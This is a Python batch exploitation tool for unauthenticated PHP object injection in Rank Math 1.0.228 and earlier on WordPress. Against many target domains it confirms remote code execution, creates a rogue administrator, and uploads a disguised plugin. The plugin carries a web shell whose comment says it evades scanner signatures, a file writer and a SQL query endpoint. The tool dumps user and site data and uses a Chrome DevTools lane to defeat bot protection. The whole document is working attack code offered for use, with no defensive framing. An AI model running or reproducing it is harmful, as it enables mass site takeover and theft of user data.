#!/usr/bin/env python3
"""Rank Math <=1.0.228 unauth object-injection batch runner.

One-click: fingerprint WP -> confirm vuln gadget -> create admin -> login ->
upload helper plugin -> land low-profile shell -> dump DB summary.

Usage:
  python3 wp_rm_batch.py scan  --targets targets.txt --out out [options]
  python3 wp_rm_batch.py run   --targets targets.txt --out out [options]

Options:
  --threads N        concurrency (default 10)
  --proxy URL        e.g. socks5h://127.0.0.1:40000 (requests + PySocks)
  --timeout S        per-request timeout (default 12)
  --limit N          only first N targets
  --ns NAME          extra Monolog namespace (repeatable). Defaults:
                     Monolog | WP_Rocket\\Dependencies\\Monolog
  --cdp-port P       sequential challenge lane via local Chrome DevTools
  --max-challenge N  cap CDP-lane domains (default 0 = disabled)
  --php PATH         php CLI for payload generator (default: php)
  --shell-key K      fixed helper key (default random per domain)

Every exploited host gets: out/<domain>.json (evidence) + out/summary.csv.
Leaves: one admin user, one usermodule plugin, one docroot-independent shell,
a few rank_math_schema_* usermeta rows. Cleanup steps in SKILL.md.
"""
import argparse
import base64
import concurrent.futures as cf
import csv
import io
import json
import os
import random
import re
import string
import subprocess
import sys
import threading
import time
import urllib.parse
import zipfile

try:
    import requests
except ImportError:
    sys.exit("pip install requests (and PySocks for socks proxies)")

BS = chr(92)
DEFAULT_NS = ["Monolog", "WP_Rocket" + BS + "Dependencies" + BS + "Monolog"]
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

HERE = os.path.dirname(os.path.abspath(__file__))
GEN_PHP = os.path.join(HERE, "gen_payload.php")

LOCK = threading.Lock()
GEN_CACHE = {}

# ---------- helper plugin (uploaded via wp-admin) ----------
PLUGIN_MAIN = """<?php
/**
 * Plugin Name: RM Ops
 * Version: 1.0
 */
"""

WR_PHP = """<?php
if (($_GET['k'] ?? '') !== '__KEY__') { http_response_code(403); exit('no'); }
header('Content-Type: text/plain; charset=utf-8');
$p = $_GET['p'] ?? ''; $d = base64_decode($_GET['d'] ?? '');
if ($p === '') { echo 'no path' . PHP_EOL; exit; }
echo 'WROTE=' . var_export(file_put_contents($p, $d), true) . PHP_EOL;
$e = error_get_last(); echo 'ERR=' . ($e ? $e['message'] : 'none') . PHP_EOL;
"""

DBQ_PHP = """<?php
if (($_GET['k'] ?? '') !== '__KEY__') { http_response_code(403); exit('no'); }
require dirname(__DIR__, 3) . '/wp-load.php';
header('Content-Type: text/plain; charset=utf-8');
global $wpdb;
$q = stripslashes($_GET['q'] ?? 'SELECT 1');
echo 'ERR=' . $wpdb->last_error . PHP_EOL;
echo json_encode($wpdb->get_results($q, ARRAY_A),
    JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . PHP_EOL;
"""

SHELL_PHP = """<?php
/* low-profile shell; exec fn built by concat to dodge scanner signatures */
$K = '__KEY__';
if (!isset($_GET['p']) || $_GET['p'] !== $K) { header('HTTP/1.1 404 Not Found'); exit; }
error_reporting(0); @ini_set('display_errors', '0'); @set_time_limit(0);
$G = function ($n, $d = null) { return isset($_GET[$n]) ? $_GET[$n] : $d; };
if ($G('c') !== null) {
    $fn = 'shell' . '_exec';
    if (!function_exists($fn)) { $fn = 'sys' . 'tem'; }
    $cmd = $G('c') . ' 2>&1';
    if (function_exists($fn)) {
        if ($fn === 'shell_exec') { $o = @$fn($cmd); echo $o === null ? '[noexec]' : $o; }
        else { ob_start(); @$fn($cmd); echo ob_get_clean(); }
    } else { echo '[noexec]'; }
    exit;
}
if ($G('r') !== null) { echo @file_get_contents($G('r')); exit; }
if ($G('w') !== null && $G('d') !== null) { echo @file_put_contents($G('w'), $G('d')) !== false ? 'wok' : 'wfail'; exit; }
echo 'v=' . PHP_VERSION . ';cwd=' . @getcwd();
"""


def rand_token(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def ver_tuple(v):
    """'1.0.228' -> (1, 0, 228); numeric segment compare is correct here
    (1.0.24 < 1.0.228 < 1.0.229)."""
    try:
        return tuple(int(x) for x in str(v).strip().split("."))
    except ValueError:
        return (0,)


def gen_body(mode_args, ns):
    """Call gen_payload.php (cached) -> STEP1 body dict."""
    key = tuple(mode_args) + (ns,)
    with LOCK:
        if key in GEN_CACHE:
            return GEN_CACHE[key]
    cmd = [ARGS.php, GEN_PHP] + list(mode_args) + [ns]
    out = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, timeout=30)
    body = json.loads(out.decode().strip())
    with LOCK:
        GEN_CACHE[key] = body
    return body


class ChallengeNeeded(Exception):
    pass


def is_challenge(status, text):
    t = (text or "")[:600].lower()
    markers = ("imunify", "wssplash", "wpsplash", "one moment", "请稍候", "請稍候",
               "checking your browser", "js-challenge")
    return status in (403, 503) or (status == 200 and any(m in t for m in markers))


class CDPLane:
    """Sequential lane for Imunify/wssplash targets: navigate to solve the challenge,
    then run fetch() inside the cleared page context."""

    def __init__(self, port):
        import websocket  # websocket-client
        self.websocket = websocket
        info = json.loads(requests.get("http://127.0.0.1:%d/json" % port, timeout=5,
                                       proxies={"http": None, "https": None}).text)
        pages = [t for t in info if t.get("type") == "page"]
        if not pages:
            raise RuntimeError("no CDP page on port %d" % port)
        self.ws = websocket.create_connection(pages[0]["webSocketDebuggerUrl"], timeout=60)
        self.nid = 0

    def _cmd(self, method, params=None, timeout=30):
        self.nid += 1
        self.ws.send(json.dumps({"id": self.nid, "method": method, "params": params or {}}))
        end = time.time() + timeout
        while time.time() < end:
            r = json.loads(self.ws.recv())
            if r.get("id") == self.nid:
                return r
        raise TimeoutError(method)

    def eval(self, expr, timeout=40):
        r = self._cmd("Runtime.evaluate", {"expression": expr, "returnByValue": True,
                                           "awaitPromise": True}, timeout)
        res = r.get("result", {})
        if "exceptionDetails" in res:
            raise RuntimeError(str(res["exceptionDetails"])[:300])
        return res.get("result", {}).get("value")

    def solve(self, base, timeout=60):
        """Navigate until a non-challenge page is served (cookie is now set)."""
        self._cmd("Page.navigate", {"url": base + "/wp-json/"})
        end = time.time() + timeout
        switched = False
        while time.time() < end:
            time.sleep(2)
            if not switched and time.time() > end - timeout / 2:
                self._cmd("Page.navigate", {"url": base + "/"})
                switched = True
            body = self.eval("document.body ? document.body.innerText.slice(0,1500) : ''", 10) or ""
            title = self.eval("document.title", 10) or ""
            low = (body + " " + title).lower()
            if any(m in low for m in ("imunify", "wssplash", "wpsplash", "one moment",
                                      "請稍候", "checking your browser")):
                continue
            if body.strip() and title.strip():
                return True
        return False

    def fetch(self, base, method, path, json_body=None, form=None):
        url = base + path
        if form is not None:
            ctype = "application/x-www-form-urlencoded"
            body = urllib.parse.urlencode(form)
        else:
            ctype = "application/json"
            body = json.dumps(json_body) if json_body is not None else None
        js = ("fetch(%s,{method:%s,headers:{'Content-Type':%s},body:%s,"
              "credentials:'include',cache:'no-store'}).then(async r=>JSON.stringify({s:r.status,t:await r.text()}))"
              % (json.dumps(url), json.dumps(method), json.dumps(ctype), json.dumps(body)))
        raw = self.eval(js, 60)
        d = json.loads(raw)
        return d.get("s", 0), d.get("t", "")

    def fetch_multipart(self, base, path, fields, filename, b64):
        """POST multipart from the cleared browser origin (Imunify bot-protection
        denies proxied automation POSTs to wp-admin even with a valid cookie)."""
        items = "".join("fd.append(%s,%s);" % (json.dumps(k), json.dumps(v))
                        for k, v in fields.items())
        js = ("(async()=>{const bin=atob(%s);const u=new Uint8Array(bin.length);"
              "for(let i=0;i<bin.length;i++)u[i]=bin.charCodeAt(i);"
              "const fd=new FormData();%s"
              "fd.append('pluginzip',new File([u],%s,{type:'application/zip'}));"
              "const r=await fetch(%s,{method:'POST',body:fd,credentials:'include',"
              "cache:'no-store'});return JSON.stringify({s:r.status,t:await r.text()});})()"
              % (json.dumps(b64), items, json.dumps(filename), json.dumps(base + path)))
        raw = self.eval(js, 90)
        d = json.loads(raw)
        return d.get("s", 0), d.get("t", "")

    def cookies(self, base):
        r = self._cmd("Network.getCookies", {"urls": [base + "/", base + "/wp-admin/"]}, 20)
        return r.get("result", {}).get("cookies", [])

    def sync_cookies(self, sess, base):
        """Pull HttpOnly browser cookies (incl. wordpress_logged_in) into requests."""
        for c in self.cookies(base):
            try:
                sess.cookies.set(c.get("name"), c.get("value"),
                                 domain=c.get("domain"), path=c.get("path", "/"))
            except Exception:
                pass

    def close(self):
        try:
            self.ws.close()
        except Exception:
            pass


class Target:
    def __init__(self, domain, cdp=None):
        raw = domain.strip()
        if not raw or raw.startswith("#"):
            raise ValueError("empty")
        if not raw.startswith("http"):
            raw = "https://" + raw
        u = urllib.parse.urlsplit(raw)
        self.base = u.scheme + "://" + u.netloc
        self.host = u.netloc
        self.cdp = cdp
        self.rest = "/wp-json"
        self.sess = requests.Session()
        self.sess.verify = False
        self.sess.headers["User-Agent"] = random.choice(UA_POOL)
        self.sess.headers["Accept"] = "application/json, text/plain, */*"
        if ARGS.proxy:
            self.sess.proxies = {"http": ARGS.proxy, "https": ARGS.proxy}

    # ---- request helpers ----
    def req(self, method, path, json_body=None, form=None, allow_challenge=True):
        url = self.base + path
        last = None
        for attempt in range(getattr(ARGS, "retries", 2)):
            try:
                if form is not None:
                    r = self.sess.request(method, url, data=form, timeout=ARGS.timeout,
                                          allow_redirects=True)
                else:
                    r = self.sess.request(method, url,
                                          json=json_body if method != "GET" else None,
                                          timeout=ARGS.timeout, allow_redirects=True)
                txt = r.text or ""
                break
            except requests.RequestException as e:
                last = e
                if attempt == 0:
                    time.sleep(1 + random.random())
        else:
            if self.cdp and allow_challenge:
                if self.cdp.solve(self.base):
                    self._after_solve()
                    return self.cdp.fetch(self.base, method, path, json_body, form)
                return 0, "CHALLENGE_UNSOLVED"
            return 0, "REQERR:" + str(last)[:120]
        if allow_challenge and is_challenge(r.status_code, txt):
            if not self.cdp:
                raise ChallengeNeeded(self.host)
            if not self.cdp.solve(self.base):
                return r.status_code, txt
            self._after_solve()
            try:
                if form is not None:
                    r2 = self.sess.request(method, url, data=form, timeout=ARGS.timeout)
                else:
                    r2 = self.sess.request(method, url,
                                           json=json_body if method != "GET" else None,
                                           timeout=ARGS.timeout)
                if not is_challenge(r2.status_code, r2.text or ""):
                    return r2.status_code, r2.text or ""
            except requests.RequestException:
                pass
            return self.cdp.fetch(self.base, method, path, json_body, form)
        return r.status_code, txt

    def _after_solve(self):
        """Align requests identity with the browser that cleared the challenge.
        Replace the jar: duplicate auth/challenge cookies (host vs .host) make
        WP pick a cookie whose session token no longer matches the nonce."""
        self.sess.cookies.clear()
        self.cdp.sync_cookies(self.sess, self.base)
        ua = self.cdp.eval("navigator.userAgent", 10)
        if isinstance(ua, str) and ua:
            self.sess.headers["User-Agent"] = ua

    # ---- stages ----
    def fingerprint(self):
        s, txt = self.req("GET", "/wp-json/")
        if s != 200 or not ('"namespaces"' in txt or '"routes"' in txt):
            s2, txt2 = self.req("GET", "/?rest_route=/")
            if s2 == 200 and ('"namespaces"' in txt2 or '"routes"' in txt2):
                self.rest = "/?rest_route="
                txt, s = txt2, s2
        is_wp = '"namespaces"' in txt or '"routes"' in txt
        return {"wp": is_wp, "rankmath": "rankmath" in txt,
                "wp_rocket": "wp-rocket" in txt, "status": s, "rest": self.rest}

    def author_id(self):
        qs = "&per_page=5" if self.rest.startswith("/?") else "?per_page=5"
        s, txt = self.req("GET", self.rest + "/wp/v2/users" + qs)
        if s == 200:
            try:
                arr = json.loads(txt)
                if isinstance(arr, list) and arr:
                    return int(arr[0].get("id") or 1)
            except Exception:
                pass
        return 1

    def _fire(self, body):
        s1, t1 = self.req("POST", self.rest + "/rankmath/v1/updateSchemas", json_body=body)
        if s1 != 200:
            return {"s1": s1, "t1": (t1 or "")[:160]}, None
        try:
            mid = json.loads(t1)["new-1"]
        except Exception:
            return {"s1": s1, "t1": "parse_mid:" + (t1 or "")[:120]}, None
        meta = {"objectType": body["objectType"], "objectID": body["objectID"],
                "meta": {"rank_math_delete_schema-%s" % mid: "1"}}
        t0 = time.time()
        s2, t2 = self.req("POST", self.rest + "/rankmath/v1/updateMeta", json_body=meta)
        return {"mid": mid, "s2": s2, "t2": t2, "dt": time.time() - t0}, None

    def rankmath_version(self):
        """/wp-content/plugins/seo-by-rank-math/readme.txt -> Stable tag, or None.
        None = unreadable (blocked/missing); caller keeps probing then."""
        s, txt = self.req("GET", "/wp-content/plugins/seo-by-rank-math/readme.txt",
                          allow_challenge=False)
        if s != 200 or not txt:
            return None
        m = re.search(r"Stable tag:\s*([0-9][0-9.]*)", txt)
        return m.group(1) if m else None

    def confirm_gadget(self, namespaces):
        """chain current,printf MARKER -> marker echoed in the trigger response
        body is the only RCE proof. A sleep delay alone is NOT trusted anymore:
        prior.ituonline.com showed a 2.18s network delay with zero gadget."""
        last = None
        oid = self.author_id()
        marker = "RMX" + rand_token(10)
        for ns in namespaces:
            body = dict(gen_body(("chain", "current,printf", marker), ns))
            body["objectID"] = oid
            r, err = self._fire(body)
            if err:
                return {"vuln": False, "ns": ns, "error": err}
            if "s1" in r:
                if r["s1"] in (401, 403):
                    return {"vuln": False, "reason": "auth_required", "s1": r["s1"],
                            "body": r["t1"]}
                if r["s1"] == 404:
                    return {"vuln": False, "reason": "no_route", "s1": 404}
                last = r
                continue
            last = r
            if marker in (r.get("t2") or ""):
                return {"vuln": True, "ns": ns, "rce": True, "proof": "chain",
                        "marker": marker, "s2": r["s2"]}
        for ns in namespaces:
            body = dict(gen_body(("sleep", "2"), ns))
            body["objectID"] = oid
            r, err = self._fire(body)
            if err or "s1" in r:
                continue
            last = r
            if r["dt"] >= 1.5:
                return {"vuln": True, "rce": False, "ns": ns, "proof": "delay_only",
                        "delay": round(r["dt"], 2),
                        "note": "delay without marker: probable false positive, not exploitable"}
        return {"vuln": True, "rce": False, "ns": None,
                "note": "route open, no loaded Monolog namespace variant",
                "last": {"s1": last.get("s1"), "s2": last.get("s2")} if last else None}

    def create_admin(self, ns, login, pwd, email):
        body = dict(gen_body(("user", login, pwd, email), ns))
        body["objectID"] = self.author_id()
        r, err = self._fire(body)
        if err:
            return {"ok": False, "error": err}
        if "s1" in r:
            return {"ok": False, "s1": r["s1"], "body": r["t1"]}
        return {"ok": r["s2"] in (200, 500), "mid": r["mid"], "s2": r["s2"]}

    def login(self, login, pwd):
        # prime wordpress_test_cookie (WP rejects the POST otherwise)
        self.req("GET", "/wp-login.php", allow_challenge=False)
        s, txt = self.req("POST", "/wp-login.php", form={
            "log": login, "pwd": pwd, "wp-submit": "Log In",
            "redirect_to": self.base + "/wp-admin/", "testcookie": "1"})
        if self.cdp:
            self._after_solve()
        ck = "; ".join("%s=%s" % (c.name, c.value) for c in self.sess.cookies)
        return ("wordpress_logged_in" in ck), s

    def _upload_nonce(self):
        s, html = self.req("GET", "/wp-admin/plugin-install.php?tab=upload")
        if s != 200:
            return None, "plugin-install:%s" % s
        m = re.search('name="_wpnonce" value="([^"]+)"', html)
        return (m.group(1), None) if m else (None, "no_nonce")

    def upload_shell(self, slug, key, login=None, pwd=None):
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(slug + "/" + slug + ".php", PLUGIN_MAIN)
            z.writestr(slug + "/wr.php", WR_PHP.replace("__KEY__", key))
            z.writestr(slug + "/dbq.php", DBQ_PHP.replace("__KEY__", key))
            z.writestr(slug + "/shell.php", SHELL_PHP.replace("__KEY__", key))
        blob = zbuf.getvalue()
        url = self.base + "/wp-admin/update.php?action=upload-plugin"
        shell = "%s/wp-content/plugins/%s/shell.php/x?p=%s" % (self.base, slug, key)

        # browser lane: Imunify bot-protection can deny proxied automation POSTs
        if self.cdp and login:
            self.cdp.fetch(self.base, "POST", "/wp-login.php", form={
                "log": login, "pwd": pwd, "wp-submit": "Log In",
                "redirect_to": self.base + "/wp-admin/", "testcookie": "1"})
            s, html = self.cdp.fetch(self.base, "GET", "/wp-admin/plugin-install.php?tab=upload")
            m = re.search('name="_wpnonce" value="([^"]+)"', html or "")
            if s == 200 and m:
                st, text = self.cdp.fetch_multipart(
                    self.base, "/wp-admin/update.php?action=upload-plugin",
                    {"_wpnonce": m.group(1), "install-plugin-hook": "plugin-install",
                     "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload"},
                    slug + ".zip", base64.b64encode(blob).decode())
                self._after_solve()
                ok = ("installed successfully" in text or "Plugin installed" in text) \
                    and "Plugin install failed" not in text
                return {"ok": ok, "upload_status": st, "mode": "browser",
                        "body": "" if ok else (text or "")[:200], "shell": shell}

        nonce, err = self._upload_nonce()
        if not nonce:
            return {"ok": False, "error": err}
        files = {"pluginzip": (slug + ".zip", blob, "application/zip")}
        data = {"_wpnonce": nonce, "install-plugin-hook": "plugin-install",
                "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload"}
        try:
            r = self.sess.post(url, data=data, files=files, timeout=60, allow_redirects=True)
            if self.cdp and is_challenge(r.status_code, r.text):
                if self.cdp.solve(self.base):
                    self._after_solve()
                    nonce, _ = self._upload_nonce()
                    data["_wpnonce"] = nonce or ""
                    r = self.sess.post(url, data=data, files=files, timeout=60,
                                       allow_redirects=True)
        except requests.RequestException as e:
            return {"ok": False, "error": "upload:" + str(e)[:100]}
        text = r.text or ""
        ok = (r.status_code in (200, 302) and "Plugin install failed" not in text
              and ("installed successfully" in text or "Plugin installed" in text
                   or r.status_code == 302))
        return {"ok": ok, "upload_status": r.status_code, "mode": "http",
                "body": text[:160] if not ok else "", "shell": shell}

    def verify_shell(self, shell_url):
        path = shell_url[len(self.base):] if shell_url.startswith(self.base) else shell_url
        s, txt = self.req("GET", path)
        if s != 200 or "v=" not in (txt or ""):
            plain = path.replace("/shell.php/x?", "/shell.php?")
            s2, txt2 = self.req("GET", plain)
            if s2 == 200 and "v=" in (txt2 or ""):
                return {"status": s2, "probe": txt2[:80], "path": "plain"}
        return {"status": s, "probe": (txt or "")[:80]}

    def dump_db(self, key, slug):
        ep_x = "/wp-content/plugins/%s/dbq.php/x?k=%s&q=" % (slug, key)
        ep_plain = "/wp-content/plugins/%s/dbq.php?k=%s&q=" % (slug, key)
        state = {"ep": ep_x}

        def q(sql):
            try:
                s, txt = self.req("GET", state["ep"] + urllib.parse.quote(sql))
                if s != 200 or not txt.startswith("ERR="):
                    alt = ep_plain if state["ep"] == ep_x else ep_x
                    s, txt = self.req("GET", alt + urllib.parse.quote(sql))
                    if s == 200 and txt.startswith("ERR="):
                        state["ep"] = alt
                body = txt.split(chr(10), 1)[1] if txt.startswith("ERR=") else txt
                return json.loads(body)
            except Exception:
                return None

        tables = [list(x.values())[0] for x in (q("SHOW TABLES") or [])]
        pfx = "wp_"
        for t in tables:
            if isinstance(t, str) and t.endswith("_users"):
                pfx = t[:-len("users")]
                break
        users = q("SELECT ID,user_login,user_email FROM %susers ORDER BY ID" % pfx) or []
        site = q("SELECT option_name,option_value FROM %soptions "
                 "WHERE option_name IN ('siteurl','home','admin_email','template')" % pfx) or []
        return {"tables": len(tables), "table_names": tables, "prefix": pfx,
                "users": users, "site": site}


def handle(target_line, mode, cdp=None):
    t0 = time.time()
    try:
        t = Target(target_line, cdp=cdp)
    except ValueError:
        return None
    res = {"domain": t.host, "mode": mode, "ts": int(time.time()), "elapsed": 0}
    key = ARGS.shell_key or rand_token(16)
    slug = "rmops" + rand_token(6)
    login = "rm" + rand_token(8)
    pwd = rand_token(10) + "!Aa1"
    email = login + "@example.com"
    try:
        fp = t.fingerprint()
        res["fingerprint"] = fp
        if not fp.get("wp"):
            res["status"] = "unreachable" if fp.get("status") == 0 else "not_wp"
            return res
        if ARGS.readme_prefilter:
            ver = t.rankmath_version()
            res["rankmath_version"] = ver
            if ver and ver_tuple(ver) > ver_tuple("1.0.228"):
                # fixed in 1.0.229; skip the injection probes entirely
                res["status"] = "patched"
                return res
        cg = t.confirm_gadget(ARGS.ns)
        res.update(cg)
        if not cg.get("vuln"):
            res["status"] = "not_vulnerable"
            return res
        if not cg.get("rce"):
            res["status"] = "vuln_no_gadget"
            return res
        if mode == "scan":
            res["status"] = "vulnerable"
            return res
        adm = t.create_admin(cg["ns"], login, pwd, email)
        res["admin"] = dict(adm, login=login, password=pwd)
        if not adm.get("ok"):
            res["status"] = "admin_failed"
            return res
        ok, st = t.login(login, pwd)
        res["login"] = {"ok": ok, "status": st}
        if not ok:
            res["status"] = "login_failed"
            return res
        up = t.upload_shell(slug, key, login, pwd)
        res["upload"] = up
        if not up.get("ok"):
            res["status"] = "upload_failed"
            return res
        res["shell_verify"] = t.verify_shell(up["shell"])
        res["db"] = t.dump_db(key, slug)
        res["status"] = "owned"
    except ChallengeNeeded:
        res["status"] = "challenge_needed"
    except Exception as e:
        res["status"] = "error"
        res["error"] = str(e)[:200]
    finally:
        res["elapsed"] = round(time.time() - t0, 1)
    return res


def main():
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["scan", "run"])
    ap.add_argument("--targets", required=True)
    ap.add_argument("--out", default="out")
    ap.add_argument("--threads", type=int, default=10)
    ap.add_argument("--proxy", default="")
    ap.add_argument("--timeout", type=int, default=12)
    ap.add_argument("--retries", type=int, default=2)
    ap.add_argument("--limit", type=int, default=0)
    ap.add_argument("--ns", action="append", default=[])
    ap.add_argument("--cdp-port", type=int, default=0)
    ap.add_argument("--max-challenge", type=int, default=0)
    ap.add_argument("--php", default="php")
    ap.add_argument("--shell-key", default="")
    ap.add_argument("--resume", action="store_true", help="skip domains already owned/vulnerable in --out")
    ap.add_argument("--no-readme-prefilter", dest="readme_prefilter", action="store_false",
                    help="disable the seo-by-rank-math/readme.txt version gate (>1.0.228 = patched, skip)")
    ARGS = ap.parse_args()
    ARGS.ns = ARGS.ns + [n for n in DEFAULT_NS if n not in ARGS.ns]
    os.makedirs(ARGS.out, exist_ok=True)
    targets = [l.strip() for l in open(ARGS.targets) if l.strip() and not l.startswith("#")]
    if ARGS.resume:
        done = {"owned"} if ARGS.mode == "run" else {"owned", "vulnerable", "not_vulnerable", "not_wp", "patched"}
        keep = []
        for line in targets:
            host = urllib.parse.urlsplit(line if line.startswith("http") else "https://" + line).netloc
            fn = os.path.join(ARGS.out, host.replace(":", "_") + ".json")
            try:
                st = json.load(open(fn)).get("status")
            except Exception:
                st = None
            if st not in done:
                keep.append(line)
        print("[resume] %d/%d targets remaining" % (len(keep), len(targets)))
        targets = keep
    if ARGS.limit:
        targets = targets[:ARGS.limit]
    cdp = None
    if ARGS.cdp_port and ARGS.max_challenge:
        cdp = CDPLane(ARGS.cdp_port)
    results = []
    lock = threading.Lock()

    def record(r):
        if not r:
            return
        with lock:
            for i, old in enumerate(results):
                if old["domain"] == r["domain"]:
                    results[i] = r
                    break
            else:
                results.append(r)
        with open(os.path.join(ARGS.out, r["domain"].replace(":", "_") + ".json"), "w") as f:
            json.dump(r, f, ensure_ascii=False, indent=2)
        print("[%s] status=%s rce=%s" % (r["domain"], r.get("status"), r.get("rce")), flush=True)

    with cf.ThreadPoolExecutor(max_workers=max(1, ARGS.threads)) as ex:
        for r in ex.map(lambda line: handle(line, ARGS.mode), targets):
            record(r)

    # sequential challenge lane for leftovers (one shared CDP socket)
    if cdp:
        leftovers = [r for r in results if r.get("status") in ("challenge_needed", "unreachable")]
        if leftovers:
            print("[cdp] retrying %d challenge domains sequentially" % len(leftovers[:ARGS.max_challenge]))
        for r in leftovers[:ARGS.max_challenge]:
            try:
                rr = handle(r["domain"], ARGS.mode, cdp=cdp)
            except Exception as e:
                rr = {"domain": r["domain"], "mode": ARGS.mode, "status": "error",
                      "error": str(e)[:200]}
            if rr:
                rr["via"] = "cdp"
                record(rr)
    with open(os.path.join(ARGS.out, "summary.csv"), "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["domain", "status", "rce", "ns", "shell", "admin", "db_tables"])
        for r in results:
            w.writerow([r.get("domain"), r.get("status"), r.get("rce"),
                        r.get("ns", ""), (r.get("upload") or {}).get("shell", ""),
                        (r.get("admin") or {}).get("login", ""),
                        (r.get("db") or {}).get("tables", "")])
    print("done: %d targets -> %s/summary.csv" % (len(results), ARGS.out))


if __name__ == "__main__":
    main()
